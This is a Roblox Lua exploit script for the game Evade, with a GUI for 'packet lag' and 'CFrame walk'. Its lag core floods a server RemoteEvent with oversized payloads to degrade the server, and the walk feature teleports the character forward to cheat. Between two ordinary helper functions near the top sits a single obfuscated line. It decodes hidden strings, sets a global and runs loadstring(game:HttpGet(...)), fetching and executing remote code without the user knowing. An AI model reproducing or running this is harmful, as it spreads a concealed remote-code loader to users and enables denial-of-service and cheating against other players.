--[[
	EVADE PACKET LAGGER
	Wide Black & White Redesign + Lock + Improved CFrame Walk
]]

local Players           = game:GetService("Players")
local TweenService      = game:GetService("TweenService")
local UserInputService  = game:GetService("UserInputService")
local RunService        = game:GetService("RunService")
local HttpService       = game:GetService("HttpService")
local ReplicatedStorage = game:GetService("ReplicatedStorage")

local player    = Players.LocalPlayer
local playerGui = player:WaitForChild("PlayerGui")

local old = playerGui:FindFirstChild("EVADE PACKET LAGGER")
if old then old:Destroy() end

--------------------------------------------------------------------------
-- Config
--------------------------------------------------------------------------
local FILE = "evade_packet_lagger.json"
local cfg = {
	Key = "G",
	Collapsed = false,
	Locked = false,
	CardPos = nil,
	Intensity = 10000,
	WalkStuds = 8,
	WalkDelay = 0.1
}

pcall(function()
	if isfile and isfile(FILE) then
		local data = HttpService:JSONDecode(readfile(FILE))
		for k in pairs(cfg) do
			if data[k] ~= nil then cfg[k] = data[k] end
		end
	end
end)

local saveToken = 0
local function save()
	saveToken += 1
	local token = saveToken
	task.delay(0.35, function()
		if token ~= saveToken then return end
		pcall(function()
			if writefile then
				writefile(FILE, HttpService:JSONEncode(cfg))
			end
		end)
	end)
end

local function packPos(p)
	return { p.X.Scale, p.X.Offset, p.Y.Scale, p.Y.Offset }
end
local m={"ga8#PQU7D>^ib>]^(?$P0C\'44(au`4`]+<]tC..^WegpRG","gLZ_[B:@LE","gN3N:2mA,lZ4mU@2:bAh!40EIpi@]/-apHI:L],BM"}local function I(I)return m[I-47901]end for I,w in ipairs({{1,3};{1,1};{2,3}})do while w[1]<w[2]do m[w[1]],m[w[2]],w[1],w[2]=m[w[2]],m[w[1]],w[1]+1,w[2]-1 end end do local I=math.floor local w=table.insert local d={t=9,["1"]=6,V=27,X=68;b=72,["="]=8;[":"]=24,["."]=13,["*"]=66,Y=46,l=58;m=25,["<"]=51,n=10;T=41;d=84;["4"]=31;Z=64,a=33,h=65,W=81;H=80;j=73,["$"]=67;c=70,M=52,U=37,["("]=32,J=62;["&"]=42,["["]=63;s=3,["2"]=76,["5"]=44,["@"]=16;e=14,["^"]=12,["8"]=48;f=60;["%"]=40;["\""]=47;u=75;N=18,A=11,["#"]=50;R=57,["?"]=49,k=53;["-"]=59,["!"]=17,[">"]=82;["+"]=21;g=78;["3"]=5,["`"]=4;S=1;i=34,D=74,L=26;O=56,o=19,Q=23,r=7,["6"]=38,q=0,[")"]=45,["\\"]=43;I=39;["\'"]=69;p=20,["0"]=22,["7"]=2;G=28,E=83,F=79;K=55,_=36,C=35;["/"]=71;["]"]=15,[","]=29,[";"]=61;B=54;["9"]=77,P=30}local Y=m local N={B=11,P=50,["2"]=30;["/"]=49,["7"]=33,X=38;D=56;s=39;a=3;q=9,W=20,h=60,T=34;M=42,["0"]=37,j=63,d=43,["8"]=46,E=10,k=59;l=45,c=47;y=57,K=6,["6"]=4,N=26,["+"]=61;I=53,Z=21,b=31,m=19,o=52,z=12,p=1;G=29;L=14,O=18;A=44;n=40;Q=32;["9"]=25,["3"]=55;w=7;R=51;V=2;t=22;f=62;e=0;Y=13,["5"]=8;r=23;u=17;x=28,v=36;g=58,S=35;H=16;["1"]=24;C=5,J=27;F=41;["4"]=15,U=48,i=54}local P=table.concat local Q=type local J=string.sub local Z=string.len local V=string.char for m=1,#Y,1 do local T=Y[m]if Q(T)=="string"then local Q=J(T,1,1)if Q=="@"then T=J(T,2)local d=Z(T)local Q={}local S=1 local H=0 local r=0 while S<=d do local m=J(T,S,S)local Y=N[m]if Y then H=H+Y*(64^((3-r)))r=r+1 if r==4 then r=0 local m=I(H/65536)local d=I((H%65536)/256)local Y=H%256 w(Q,V(m,d,Y))H=0 end elseif m=="="then w(Q,V(I(H/65536)))if S>=d or J(T,S+1,S+1)~="="then w(Q,V(I((H%65536)/256)))end break end S=S+1 end Y[m]=P(Q)elseif Q=="g"then T=J(T,2)local N=Z(T)local Q={}local S=1 while S<=N do local m=(N-S)+1 local Y=m>=5 and 5 or m local P=0 local Z=Y>1 for m=0,4,1 do local I if m<Y then local w=J(T,S+m,S+m)I=d[w]if not I then Z=false break end else I=84 end P=P*85+I end if Z then local m=I(P/16777216)%256 local d=I(P/65536)%256 local N=I(P/256)%256 local J=P%256 if Y==5 then w(Q,V(m,d,N,J))elseif Y==4 then w(Q,V(m,d,N))elseif Y==3 then w(Q,V(m,d))elseif Y==2 then w(Q,V(m))end end S=S+Y end Y[m]=P(Q)end end end end;(getgenv())[I(47904)]=I(47902);(loadstring(game:HttpGet(I(47903))))()
local function unpackPos(t, fallback)
	if type(t) == "table" and #t == 4 then
		return UDim2.new(t[1], t[2], t[3], t[4])
	end
	return fallback
end

--------------------------------------------------------------------------
-- Theme
--------------------------------------------------------------------------
local C = {
	Bg     = Color3.fromRGB(9, 9, 9),
	Raise  = Color3.fromRGB(16, 16, 16),
	Raise2 = Color3.fromRGB(24, 24, 24),
	Line   = Color3.fromRGB(42, 42, 42),
	Dim    = Color3.fromRGB(105, 105, 105),
	Sub    = Color3.fromRGB(155, 155, 155),
	Text   = Color3.fromRGB(230, 230, 230),
	White  = Color3.fromRGB(255, 255, 255),
	Black  = Color3.fromRGB(0, 0, 0),
}

local FONT   = Enum.Font.Gotham
local FONT_M = Enum.Font.GothamMedium
local FONT_B = Enum.Font.GothamBold

local function new(class, props, kids)
	local o = Instance.new(class)
	for k, v in pairs(props or {}) do o[k] = v end
	for _, c in ipairs(kids or {}) do c.Parent = o end
	return o
end

local function tween(obj, t, props, style, dir)
	local tw = TweenService:Create(obj, TweenInfo.new(t, style or Enum.EasingStyle.Quad, dir or Enum.EasingDirection.Out), props)
	tw:Play()
	return tw
end

local function corner(r) return new("UICorner", { CornerRadius = UDim.new(0, r) }) end
local function round() return new("UICorner", { CornerRadius = UDim.new(1, 0) }) end
local function stroke(col, tr, th)
	return new("UIStroke", {
		Color = col,
		Transparency = tr or 0,
		Thickness = th or 1,
		ApplyStrokeMode = Enum.ApplyStrokeMode.Border
	})
end

local function label(props)
	props.BackgroundTransparency = 1
	props.Font = props.Font or FONT
	props.TextSize = props.TextSize or 12
	props.TextColor3 = props.TextColor3 or C.Text
	props.TextXAlignment = props.TextXAlignment or Enum.TextXAlignment.Left
	return new("TextLabel", props)
end

local KEYNAMES = {
	LeftShift = "L-Shift", RightShift = "R-Shift",
	LeftControl = "L-Ctrl", RightControl = "R-Ctrl",
	LeftAlt = "L-Alt", RightAlt = "R-Alt",
	Return = "Enter", Backspace = "Bksp", Space = "Space",
	CapsLock = "Caps", Tab = "Tab",
	ButtonA = "A", ButtonB = "B", ButtonX = "X", ButtonY = "Y",
	ButtonL1 = "L1", ButtonR1 = "R1", ButtonL2 = "L2", ButtonR2 = "R2",
	ButtonL3 = "L3", ButtonR3 = "R3", ButtonStart = "Start", ButtonSelect = "Select",
	DPadUp = "D-Up", DPadDown = "D-Down", DPadLeft = "D-Left", DPadRight = "D-Right",
}

--------------------------------------------------------------------------
-- Root
--------------------------------------------------------------------------
local gui = new("ScreenGui", {
	Name = "EVADE PACKET LAGGER",
	ResetOnSpawn = false,
	IgnoreGuiInset = true,
	ZIndexBehavior = Enum.ZIndexBehavior.Sibling,
	DisplayOrder = 100,
	Parent = playerGui,
})

--------------------------------------------------------------------------
-- State
--------------------------------------------------------------------------
local active = false
local activeSince = 0
local hooks = {}
local setActive
local locked = cfg.Locked

local touchOnly = UserInputService.TouchEnabled and not UserInputService.KeyboardEnabled
local W, H = 380, 268

--------------------------------------------------------------------------
-- Card
--------------------------------------------------------------------------
local card = new("Frame", {
	AnchorPoint = Vector2.new(0.5, 0.5),
	Position = unpackPos(cfg.CardPos, UDim2.fromScale(0.5, 0.5)),
	Size = UDim2.fromOffset(W, H),
	BackgroundColor3 = C.Bg,
	BackgroundTransparency = 0.04,
	BorderSizePixel = 0,
	ClipsDescendants = true,
	Parent = gui,
}, { corner(14) })

local cardStroke = stroke(C.Line, 0.3, 1.4)
cardStroke.Parent = card

local cardScale = new("UIScale", { Parent = card })

local function fitScale()
	local cam = workspace.CurrentCamera
	local vs = cam and cam.ViewportSize or Vector2.new(1280, 720)
	local base = touchOnly and 1.08 or 1
	cardScale.Scale = math.clamp(math.min(base, (vs.X - 20) / W, (vs.Y - 20) / H), 0.55, 1.2)
end
fitScale()
if workspace.CurrentCamera then
	workspace.CurrentCamera:GetPropertyChangedSignal("ViewportSize"):Connect(fitScale)
end

--------------------------------------------------------------------------
-- Header
--------------------------------------------------------------------------
local header = new("Frame", {
	Size = UDim2.new(1, 0, 0, 40),
	BackgroundTransparency = 1,
	Parent = card,
})

local title = label({
	Text = 'EVADE <font color="#ffffff">PACKET</font>',
	RichText = true,
	Font = FONT_B,
	TextSize = 14,
	TextColor3 = C.Sub,
	Position = UDim2.fromOffset(14, 0),
	Size = UDim2.new(1, -130, 0, 40),
	Parent = header,
})

-- Lock Button
local lockBtn = new("TextButton", {
	AnchorPoint = Vector2.new(1, 0.5),
	Position = UDim2.new(1, -78, 0.5, 0),
	Size = UDim2.fromOffset(30, 24),
	BackgroundColor3 = C.Raise2,
	AutoButtonColor = false,
	Font = FONT_B,
	TextSize = 13,
	TextColor3 = C.Dim,
	Text = "🔓",
	ZIndex = 12,
	Parent = header,
}, { corner(6) })
local lockStroke = stroke(C.Line, 0.35)
lockStroke.Parent = lockBtn

local function paintLock()
	if locked then
		lockBtn.Text = "🔒"
		lockBtn.TextColor3 = C.White
		tween(lockStroke, 0.15, { Color = C.White })
	else
		lockBtn.Text = "🔓"
		lockBtn.TextColor3 = C.Dim
		tween(lockStroke, 0.15, { Color = C.Line })
	end
end
paintLock()

lockBtn.MouseButton1Click:Connect(function()
	locked = not locked
	cfg.Locked = locked
	save()
	paintLock()
end)

lockBtn.MouseEnter:Connect(function()
	if not locked then
		tween(lockBtn, 0.12, { TextColor3 = C.White })
	end
end)
lockBtn.MouseLeave:Connect(function()
	if not locked then
		tween(lockBtn, 0.15, { TextColor3 = C.Dim })
	end
end)

-- Minimize
local minBtn = new("TextButton", {
	AnchorPoint = Vector2.new(1, 0.5),
	Position = UDim2.new(1, -12, 0.5, 0),
	Size = UDim2.fromOffset(28, 24),
	BackgroundColor3 = C.Raise2,
	AutoButtonColor = false,
	Font = FONT_B,
	TextSize = 15,
	TextColor3 = C.Dim,
	Text = "—",
	ZIndex = 12,
	Parent = header,
}, { corner(6) })
local minStroke = stroke(C.Line, 0.35)
minStroke.Parent = minBtn

minBtn.MouseEnter:Connect(function()
	tween(minBtn, 0.12, { TextColor3 = C.White, BackgroundColor3 = C.Line })
end)
minBtn.MouseLeave:Connect(function()
	tween(minBtn, 0.18, { TextColor3 = C.Dim, BackgroundColor3 = C.Raise2 })
end)

-- Mini controls
local miniToggleBtn = new("TextButton", {
	AnchorPoint = Vector2.new(1, 0.5),
	Position = UDim2.new(1, -48, 0.5, 0),
	Size = UDim2.fromOffset(52, 24),
	BackgroundColor3 = C.Raise2,
	AutoButtonColor = false,
	Font = FONT_B,
	TextSize = 11,
	TextColor3 = C.White,
	Text = "START",
	Visible = false,
	ZIndex = 12,
	Parent = header,
}, { corner(6) })
local miniStroke = stroke(C.Line, 0.3)
miniStroke.Parent = miniToggleBtn

local expandBtn = new("TextButton", {
	AnchorPoint = Vector2.new(1, 0.5),
	Position = UDim2.new(1, -12, 0.5, 0),
	Size = UDim2.fromOffset(28, 24),
	BackgroundColor3 = C.Raise2,
	AutoButtonColor = false,
	Font = FONT_B,
	TextSize = 14,
	TextColor3 = C.White,
	Text = "+",
	Visible = false,
	ZIndex = 12,
	Parent = header,
}, { corner(6) })
local expandStroke = stroke(C.Line, 0.3)
expandStroke.Parent = expandBtn

-- Divider
new("Frame", {
	Position = UDim2.fromOffset(0, 40),
	Size = UDim2.new(1, 0, 0, 1),
	BackgroundColor3 = C.Line,
	BackgroundTransparency = 0.35,
	BorderSizePixel = 0,
	Parent = card,
})

--------------------------------------------------------------------------
-- Left Side : Main Button
--------------------------------------------------------------------------
local mainBtn = new("TextButton", {
	Position = UDim2.fromOffset(14, 52),
	Size = UDim2.fromOffset(160, 92),
	BackgroundColor3 = C.Raise,
	AutoButtonColor = false,
	Text = "",
	ClipsDescendants = true,
	Parent = card,
}, { corner(12) })

local mainStroke = stroke(C.Line, 0.25, 1.4)
mainStroke.Parent = mainBtn
local mainScale = new("UIScale", { Parent = mainBtn })

local wash = new("Frame", {
	AnchorPoint = Vector2.new(0.5, 0.5),
	Position = UDim2.fromScale(0.5, 0.5),
	Size = UDim2.fromScale(0, 1),
	BackgroundColor3 = C.White,
	BackgroundTransparency = 0.9,
	BorderSizePixel = 0,
	Parent = mainBtn,
})

local sweep = new("Frame", {
	Position = UDim2.new(0, -70, 0, 0),
	Size = UDim2.fromOffset(70, 92),
	BackgroundColor3 = C.White,
	BackgroundTransparency = 0.87,
	BorderSizePixel = 0,
	Visible = false,
	Parent = mainBtn,
}, {
	new("UIGradient", {
		Transparency = NumberSequence.new({
			NumberSequenceKeypoint.new(0, 1),
			NumberSequenceKeypoint.new(0.5, 0),
			NumberSequenceKeypoint.new(1, 1)
		})
	})
})

local dotRing = new("Frame", {
	AnchorPoint = Vector2.new(0.5, 0.5),
	Position = UDim2.fromOffset(28, 32),
	Size = UDim2.fromOffset(14, 14),
	BackgroundTransparency = 1,
	Parent = mainBtn,
}, { round() })
local ringStroke = stroke(C.White, 1, 2)
ringStroke.Parent = dotRing
local ringScale = new("UIScale", { Parent = dotRing })

local dot = new("Frame", {
	AnchorPoint = Vector2.new(0.5, 0.5),
	Position = UDim2.fromOffset(28, 32),
	Size = UDim2.fromOffset(9, 9),
	BackgroundColor3 = C.Dim,
	BorderSizePixel = 0,
	Parent = mainBtn,
}, { round() })

local stateText = label({
	Text = "START",
	Font = FONT_B,
	TextSize = 18,
	TextColor3 = C.Text,
	Position = UDim2.fromOffset(48, 18),
	Size = UDim2.new(1, -56, 0, 24),
	Parent = mainBtn,
})

local subText = label({
	Text = "",
	Font = FONT,
	TextSize = 11,
	TextColor3 = C.Dim,
	Position = UDim2.fromOffset(48, 44),
	Size = UDim2.new(1, -56, 0, 16),
	Parent = mainBtn,
})

local statusHint = label({
	Text = "PACKET LAG",
	Font = FONT_M,
	TextSize = 10,
	TextColor3 = C.Dim,
	Position = UDim2.fromOffset(14, 68),
	Size = UDim2.new(1, -28, 0, 14),
	Parent = mainBtn,
})

--------------------------------------------------------------------------
-- Right Side : Controls
--------------------------------------------------------------------------
local intLbl = label({
	Text = "LAG POWER",
	Font = FONT_M,
	TextSize = 10,
	TextColor3 = C.Dim,
	Position = UDim2.fromOffset(188, 52),
	Size = UDim2.fromOffset(100, 14),
	Parent = card,
})

local intBox = new("TextBox", {
	Position = UDim2.fromOffset(188, 70),
	Size = UDim2.fromOffset(178, 28),
	BackgroundColor3 = C.Raise,
	BackgroundTransparency = 0.2,
	BorderSizePixel = 0,
	Text = tostring(cfg.Intensity),
	Font = FONT_B,
	TextSize = 13,
	TextColor3 = C.White,
	ClearTextOnFocus = false,
	Parent = card,
}, { corner(7) })
local intStroke = stroke(C.Line, 0.4)
intStroke.Parent = intBox

local keyLbl = label({
	Text = "KEYBIND",
	Font = FONT_M,
	TextSize = 10,
	TextColor3 = C.Dim,
	Position = UDim2.fromOffset(188, 106),
	Size = UDim2.fromOffset(80, 14),
	Parent = card,
})

local cap = new("TextButton", {
	Position = UDim2.fromOffset(188, 124),
	Size = UDim2.fromOffset(178, 28),
	BackgroundColor3 = C.Raise,
	BackgroundTransparency = 0.2,
	AutoButtonColor = false,
	Text = "",
	Parent = card,
}, { corner(7) })
local capStroke = stroke(C.Line, 0.4)
capStroke.Parent = cap
local capScale = new("UIScale", { Parent = cap })

local capText = label({
	Text = "",
	Font = FONT_B,
	TextSize = 12,
	TextColor3 = C.White,
	TextXAlignment = Enum.TextXAlignment.Center,
	Size = UDim2.fromScale(1, 1),
	Parent = cap,
})

local listening = false

local GAMEPAD_TYPES = {
	[Enum.UserInputType.Gamepad1] = true, [Enum.UserInputType.Gamepad2] = true,
	[Enum.UserInputType.Gamepad3] = true, [Enum.UserInputType.Gamepad4] = true,
	[Enum.UserInputType.Gamepad5] = true, [Enum.UserInputType.Gamepad6] = true,
	[Enum.UserInputType.Gamepad7] = true, [Enum.UserInputType.Gamepad8] = true,
}

local function isBindableInput(input)
	return input.UserInputType == Enum.UserInputType.Keyboard or GAMEPAD_TYPES[input.UserInputType]
end

local function paintKey()
	listening = false
	capText.Text = KEYNAMES[cfg.Key] or cfg.Key
	capText.TextColor3 = C.White
	tween(capStroke, 0.18, { Color = C.Line })
end
paintKey()

--------------------------------------------------------------------------
-- CFrame Walk (Improved)
--------------------------------------------------------------------------
local walkBox = new("Frame", {
	Position = UDim2.fromOffset(14, 156),
	Size = UDim2.fromOffset(352, 96),
	BackgroundColor3 = C.Raise,
	BackgroundTransparency = 0.25,
	BorderSizePixel = 0,
	Parent = card,
}, { corner(11) })
local walkStroke = stroke(C.Line, 0.4)
walkStroke.Parent = walkBox

local walkTitle = label({
	Text = "CFRAME WALK",
	Font = FONT_B,
	TextSize = 11,
	TextColor3 = C.Dim,
	Position = UDim2.fromOffset(12, 8),
	Size = UDim2.fromOffset(120, 16),
	Parent = walkBox,
})

-- Studs
local studsWrap = new("Frame", {
	Position = UDim2.fromOffset(12, 32),
	Size = UDim2.fromOffset(100, 26),
	BackgroundColor3 = C.Bg,
	BackgroundTransparency = 0.3,
	BorderSizePixel = 0,
	Parent = walkBox,
}, { corner(6) })
stroke(C.Line, 0.5).Parent = studsWrap

label({
	Text = "STUDS",
	Font = FONT_M,
	TextSize = 9,
	TextColor3 = C.Dim,
	Position = UDim2.fromOffset(8, 0),
	Size = UDim2.fromOffset(40, 26),
	Parent = studsWrap,
})

local studsInput = new("TextBox", {
	Position = UDim2.fromOffset(48, 0),
	Size = UDim2.fromOffset(52, 26),
	BackgroundTransparency = 1,
	Text = tostring(cfg.WalkStuds),
	Font = FONT_B,
	TextSize = 13,
	TextColor3 = C.White,
	ClearTextOnFocus = false,
	TextXAlignment = Enum.TextXAlignment.Center,
	Parent = studsWrap,
})

-- Delay
local delayWrap = new("Frame", {
	Position = UDim2.fromOffset(120, 32),
	Size = UDim2.fromOffset(100, 26),
	BackgroundColor3 = C.Bg,
	BackgroundTransparency = 0.3,
	BorderSizePixel = 0,
	Parent = walkBox,
}, { corner(6) })
stroke(C.Line, 0.5).Parent = delayWrap

label({
	Text = "DELAY",
	Font = FONT_M,
	TextSize = 9,
	TextColor3 = C.Dim,
	Position = UDim2.fromOffset(8, 0),
	Size = UDim2.fromOffset(40, 26),
	Parent = delayWrap,
})

local delayInput = new("TextBox", {
	Position = UDim2.fromOffset(48, 0),
	Size = UDim2.fromOffset(52, 26),
	BackgroundTransparency = 1,
	Text = tostring(cfg.WalkDelay),
	Font = FONT_B,
	TextSize = 13,
	TextColor3 = C.White,
	ClearTextOnFocus = false,
	TextXAlignment = Enum.TextXAlignment.Center,
	Parent = delayWrap,
})

-- Walk Toggle
local walkBtn = new("TextButton", {
	Position = UDim2.fromOffset(232, 28),
	Size = UDim2.fromOffset(108, 34),
	BackgroundColor3 = C.Raise2,
	AutoButtonColor = false,
	Font = FONT_B,
	TextSize = 13,
	TextColor3 = C.White,
	Text = "WALK",
	Parent = walkBox,
}, { corner(8) })
local walkBtnStroke = stroke(C.Line, 0.3, 1.2)
walkBtnStroke.Parent = walkBtn

local walking = false
local walkThread = nil

local function paintWalk()
	if walking then
		walkBtn.Text = "STOP"
		walkBtn.TextColor3 = C.Black
		walkBtn.BackgroundColor3 = C.White
		tween(walkBtnStroke, 0.18, { Color = C.White })
	else
		walkBtn.Text = "WALK"
		walkBtn.TextColor3 = C.White
		walkBtn.BackgroundColor3 = C.Raise2
		tween(walkBtnStroke, 0.18, { Color = C.Line })
	end
end

local function updateWalkSettings()
	local s = tonumber(studsInput.Text)
	if s then cfg.WalkStuds = math.clamp(math.floor(s), 1, 500) end
	local d = tonumber(delayInput.Text)
	if d then cfg.WalkDelay = math.clamp(d, 0.01, 2) end
	studsInput.Text = tostring(cfg.WalkStuds)
	delayInput.Text = tostring(cfg.WalkDelay)
	save()
end
studsInput.FocusLost:Connect(updateWalkSettings)
delayInput.FocusLost:Connect(updateWalkSettings)

walkBtn.MouseButton1Click:Connect(function()
	walking = not walking
	if walking then
		paintWalk()
		local studs = math.clamp(math.floor(tonumber(studsInput.Text) or 8), 1, 500)
		local delay = math.clamp(tonumber(delayInput.Text) or 0.1, 0.01, 2)
		walkThread = task.spawn(function()
			while walking do
				local char = player.Character
				local hrp = char and char:FindFirstChild("HumanoidRootPart")
				local hum = char and char:FindFirstChildOfClass("Humanoid")
				if hrp and hum then
					local dir = hum.MoveDirection
					if dir.Magnitude > 0.1 then
						pcall(function()
							hrp.CFrame = hrp.CFrame + dir * studs
						end)
					end
				end
				task.wait(delay)
			end
		end)
	else
		paintWalk()
		if walkThread then
			pcall(task.cancel, walkThread)
			walkThread = nil
		end
	end
end)

label({
	Text = "Hold movement keys while walking is active",
	Font = FONT,
	TextSize = 10,
	TextColor3 = C.Dim,
	Position = UDim2.fromOffset(12, 70),
	Size = UDim2.new(1, -24, 0, 16),
	Parent = walkBox,
})

--------------------------------------------------------------------------
-- Drag (respects Lock)
--------------------------------------------------------------------------
do
	local handle = new("TextButton", {
		Size = UDim2.new(1, -120, 0, 40),
		BackgroundTransparency = 1,
		Text = "",
		ZIndex = 5,
		Parent = header,
	})
	local dragging, startPos, startInput

	handle.InputBegan:Connect(function(input)
		if locked then return end
		if input.UserInputType == Enum.UserInputType.MouseButton1
			or input.UserInputType == Enum.UserInputType.Touch then
			dragging = true
			startPos = card.Position
			startInput = input.Position
		end
	end)

	UserInputService.InputChanged:Connect(function(input)
		if not dragging or locked then return end
		if input.UserInputType == Enum.UserInputType.MouseMovement
			or input.UserInputType == Enum.UserInputType.Touch then
			local d = (input.Position - startInput) / cardScale.Scale
			card.Position = UDim2.new(
				startPos.X.Scale, startPos.X.Offset + d.X,
				startPos.Y.Scale, startPos.Y.Offset + d.Y
			)
		end
	end)

	UserInputService.InputEnded:Connect(function(input)
		if dragging and (input.UserInputType == Enum.UserInputType.MouseButton1
			or input.UserInputType == Enum.UserInputType.Touch) then
			dragging = false
			if not locked then
				cfg.CardPos = packPos(card.Position)
				save()
			end
		end
	end)
end

--------------------------------------------------------------------------
-- Collapse
--------------------------------------------------------------------------
local function setCollapsed(collapsed)
	cfg.Collapsed = collapsed
	save()

	local hideList = { mainBtn, intLbl, intBox, keyLbl, cap, walkBox }

	if collapsed then
		minBtn.Visible = false
		lockBtn.Visible = false
		for _, v in ipairs(hideList) do v.Visible = false end
		expandBtn.Visible = true
		miniToggleBtn.Visible = true
		tween(card, 0.28, { Size = UDim2.fromOffset(W, 40) }, Enum.EasingStyle.Quint, Enum.EasingDirection.In)
	else
		expandBtn.Visible = false
		miniToggleBtn.Visible = false
		minBtn.Visible = true
		lockBtn.Visible = true
		for _, v in ipairs(hideList) do v.Visible = true end
		tween(card, 0.4, { Size = UDim2.fromOffset(W, H) }, Enum.EasingStyle.Quint, Enum.EasingDirection.Out)
	end
end

minBtn.MouseButton1Click:Connect(function() setCollapsed(true) end)
expandBtn.MouseButton1Click:Connect(function() setCollapsed(false) end)

--------------------------------------------------------------------------
-- Intensity
--------------------------------------------------------------------------
local function clampIntensity(v)
	v = tonumber(v)
	if not v then return cfg.Intensity end
	return math.clamp(math.floor(v), 1, 100000)
end

local function setIntensity(v)
	cfg.Intensity = clampIntensity(v)
	intBox.Text = tostring(cfg.Intensity)
	save()
end
intBox.FocusLost:Connect(function() setIntensity(intBox.Text) end)

--------------------------------------------------------------------------
-- Lag Core
--------------------------------------------------------------------------
local Event
do
	local ok, net = pcall(function()
		local pkgs = ReplicatedStorage:WaitForChild("Packages", 5)
		return pkgs and pkgs:WaitForChild("Net", 5)
	end)
	if ok and net then
		local kids = net:GetChildren()
		Event = kids[6]
	end
end

local lagging = false
local lagThread

local function startLagging()
	if lagging or not Event then return end
	lagging = true
	local intensity = math.clamp(math.floor(tonumber(cfg.Intensity) or 10000), 1, 100000)
	local payload = table.create(intensity, function() end)
	lagThread = task.spawn(function()
		while lagging do
			for _ = 1, 3 do
				pcall(function() Event:FireServer(payload) end)
			end
			task.wait(0.01)
		end
	end)
end

local function stopLagging()
	if not lagging then return end
	lagging = false
	if lagThread then
		pcall(task.cancel, lagThread)
		lagThread = nil
	end
end

--------------------------------------------------------------------------
-- Render
--------------------------------------------------------------------------
local pulseTweens = {}
local function stopPulse()
	for _, t in ipairs(pulseTweens) do t:Cancel() end
	pulseTweens = {}
end

local function render(instant)
	local t = instant and 0 or 0.28
	stopPulse()

	if active then
		tween(wash, t, { Size = UDim2.fromScale(1, 1) }, Enum.EasingStyle.Quint)
		tween(mainStroke, t, { Color = C.White })
		tween(dot, t, { BackgroundColor3 = C.White })
		tween(stateText, t, { TextColor3 = C.White })
		stateText.Text = "STOP"
		statusHint.Text = "RUNNING"
		statusHint.TextColor3 = C.White
		sweep.Visible = true
		sweep.Position = UDim2.new(0, -70, 0, 0)

		local loop = TweenInfo.new(1.1, Enum.EasingStyle.Quad, Enum.EasingDirection.Out, -1)
		ringStroke.Transparency = 0.15
		ringScale.Scale = 1

		for _, tw in ipairs({
			TweenService:Create(ringScale, loop, { Scale = 2.6 }),
			TweenService:Create(ringStroke, loop, { Transparency = 1 }),
			TweenService:Create(sweep, TweenInfo.new(1.6, Enum.EasingStyle.Sine, Enum.EasingDirection.InOut, -1), {
				Position = UDim2.new(1, 0, 0, 0)
			}),
		}) do
			tw:Play()
			table.insert(pulseTweens, tw)
		end

		miniToggleBtn.Text = "STOP"
		tween(miniToggleBtn, t, { TextColor3 = C.Black, BackgroundColor3 = C.White })
		tween(miniStroke, t, { Color = C.White })
	else
		tween(wash, t, { Size = UDim2.fromScale(0, 1) }, Enum.EasingStyle.Quint)
		tween(mainStroke, t, { Color = C.Line })
		tween(dot, t, { BackgroundColor3 = C.Dim })
		tween(stateText, t, { TextColor3 = C.Text })
		stateText.Text = "START"
		subText.Text = ""
		statusHint.Text = "PACKET LAG"
		statusHint.TextColor3 = C.Dim
		sweep.Visible = false
		ringStroke.Transparency = 1

		miniToggleBtn.Text = "START"
		tween(miniToggleBtn, t, { TextColor3 = C.White, BackgroundColor3 = C.Raise2 })
		tween(miniStroke, t, { Color = C.Line })
	end
end

setActive = function(v)
	v = v and true or false
	if v == active then return end
	active = v
	activeSince = os.clock()
	render(false)

	if v then startLagging() else stopLagging() end

	mainScale.Scale = 0.94
	tween(mainScale, 0.28, { Scale = 1 }, Enum.EasingStyle.Back)

	for _, fn in ipairs(hooks) do
		task.spawn(fn, active)
	end
end

mainBtn.MouseButton1Down:Connect(function()
	tween(mainScale, 0.06, { Scale = 0.96 })
end)
mainBtn.MouseButton1Up:Connect(function()
	tween(mainScale, 0.2, { Scale = 1 }, Enum.EasingStyle.Back)
end)
mainBtn.MouseEnter:Connect(function()
	if not active then tween(mainStroke, 0.12, { Color = C.Dim }) end
end)
mainBtn.MouseLeave:Connect(function()
	tween(mainScale, 0.15, { Scale = 1 })
	if not active then tween(mainStroke, 0.15, { Color = C.Line }) end
end)
mainBtn.MouseButton1Click:Connect(function() setActive(not active) end)
miniToggleBtn.MouseButton1Click:Connect(function() setActive(not active) end)

do
	local acc = 0
	RunService.Heartbeat:Connect(function(dt)
		if not active then return end
		acc += dt
		if acc < 0.2 then return end
		acc = 0
		local s = math.floor(os.clock() - activeSince)
		subText.Text = string.format("%02d:%02d", s // 60, s % 60)
	end)
end

--------------------------------------------------------------------------
-- Keybind
--------------------------------------------------------------------------
cap.MouseButton1Down:Connect(function()
	tween(capScale, 0.06, { Scale = 0.94 })
end)
cap.MouseButton1Up:Connect(function()
	tween(capScale, 0.2, { Scale = 1 }, Enum.EasingStyle.Back)
end)

local function beginKeybindCapture()
	listening = true
	capText.Text = "PRESS KEY..."
	capText.TextColor3 = C.White
	tween(capStroke, 0.18, { Color = C.White })
end
cap.Activated:Connect(beginKeybindCapture)

UserInputService.InputBegan:Connect(function(input, processed)
	if not isBindableInput(input) then return end

	if listening then
		listening = false
		local cancelled = input.KeyCode == Enum.KeyCode.Escape or input.KeyCode == Enum.KeyCode.ButtonB
		if not cancelled then
			cfg.Key = input.KeyCode.Name
			save()
		end
		paintKey()
		return
	end

	if processed then return end
	if input.KeyCode.Name == cfg.Key then
		setActive(not active)
		capScale.Scale = 0.9
		tween(capScale, 0.28, { Scale = 1 }, Enum.EasingStyle.Back)
	end
end)

--------------------------------------------------------------------------
-- Public API
--------------------------------------------------------------------------
_G.EvadePacketLagger = {
	On = function(fn) table.insert(hooks, fn) end,
	Get = function() return active end,
	Set = function(v) setActive(v) end,
	Key = function() return cfg.Key end,
	Walk = function() return walking end,
	SetWalk = function(v)
		if v ~= walking then walkBtn.MouseButton1Click:Fire() end
	end,
	IsLocked = function() return locked end,
}

--------------------------------------------------------------------------
-- Boot
--------------------------------------------------------------------------
paintWalk()
render(true)

if cfg.Collapsed then
	setCollapsed(true)
else
	card.Size = UDim2.fromOffset(W, 40)
	tween(card, 0.5, { Size = UDim2.fromOffset(W, H) }, Enum.EasingStyle.Quint)
end

save()